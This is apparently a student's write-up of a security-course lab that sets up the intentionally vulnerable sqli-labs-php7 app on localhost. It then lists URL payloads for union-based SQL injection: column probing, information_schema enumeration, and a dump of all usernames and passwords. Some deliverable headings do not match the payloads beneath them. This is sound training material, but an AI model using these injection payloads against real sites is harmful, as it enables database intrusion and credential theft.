# Lab 9.1 SQLi Review

Note: Made week9 folder

## Preparation
* Mysqld configuration on Kali
```
sudo systemctl enable mysqld 
sudo systemctl start mysqld
sudo mysql_secure_installation
```
* Note, current root password for mysql is nothing so hit [Enter]
```
Switch to unix_socket authentication [Y/n] n
Change the root password? [Y/n] Y
Remove anonymous users? [Y/n] y
Disallow root login remotely? [Y/n] y
Remove test database and access to it? [Y/n] y
Reload privilege tables now? [Y/n] y
```
* clone the sqli-labs-php git repository
```
mkdir -p ~/week9 (DID THIS AT START OF LAB, SKIP)
cd ~/week9 (DID THIS AT START OF LAB, SKIP)
git clone https://github.com/skyblueee/sqli-labs-php7.git
cd sqli-labs-php7
```
* edit sql-connections/db-creds.inc
```
sudo nano sql-connections/db-creds.inc
```
![image](https://user-images.githubusercontent.com/60114072/200608065-6e6533ba-9c21-41f9-a4d0-f6dcf1b9c33f.png)
* for $dbuser, add a password, ```^x,y```

## start the application
* access the application and click on the Setup/reset Database for labs link.
```
pwd
php -S 127.0.0.1:8090 -t .
```
* open a browser web page, enter ```127.0.0.1:8090``` in search bar
![image](https://user-images.githubusercontent.com/60114072/200610340-f3d55c24-1aec-4373-8e76-a8a71b22aa06.png)
* open a browser web page, enter ```127.0.0.1:8090/sql-connections/setup-db.php``` in search bar
![image](https://user-images.githubusercontent.com/60114072/200627003-27b182ac-10b1-4012-8031-230c8a34b527.png)
![image](https://user-images.githubusercontent.com/60114072/200611236-ab161bb8-2e88-4931-8d19-3dffc77a598f.png)
![image](https://user-images.githubusercontent.com/60114072/200611459-d303e12b-3cac-4ab3-9659-ca7b2b724298.png)

## Deliverables
Add increased error handling and a debug statement for the raw sql as shown below.  By default php8 will suppress many of the error messages.
```
in kali terminal
cd /week9/sqli-labs-php7/Less-1
sudo nano index.php
```
* Add the following lines:
<img width="849" alt="Deliverable 0" src="https://user-images.githubusercontent.com/60114072/200628431-f7df5778-55f9-4568-afab-180bcbc9633f.png">

* Go through the following [SQLi walk through](https://dinohacks.blogspot.com/2019/09/audi-sqli-labs-lesson-1-walkthrough.html)
* Capture and label screenshots for:
```
cd /week9/sqli-labs-php7
php -S 127.0.0.1:8090 -t .
```
* Open chrome, enter ```localhost/sqli-labs-php7/Less-1/``` in search bar

### Deliverable 1. Display the Login name and password for arbitrary user
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=1
``` 
### Deliverable 2. Error condition when number of columns are exceeded
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=1' order by 4%20--+
```
### Deliverable 3. A Union select that displays your own value for login name and password
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=-1' union select 1,user(),database()%20--+
``` 
### Deliverable 4. Another union that displays the mysql user and database
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=-1' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()--+
```
### Deliverable 5. A union that dumps all the tables in the current database
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=-1' union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database()--+
``` 
### Deliverable 6. A union that dumps all the usernames and passwords
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=-1' union select 1,group_concat(username),group_concat(password) from users --+
```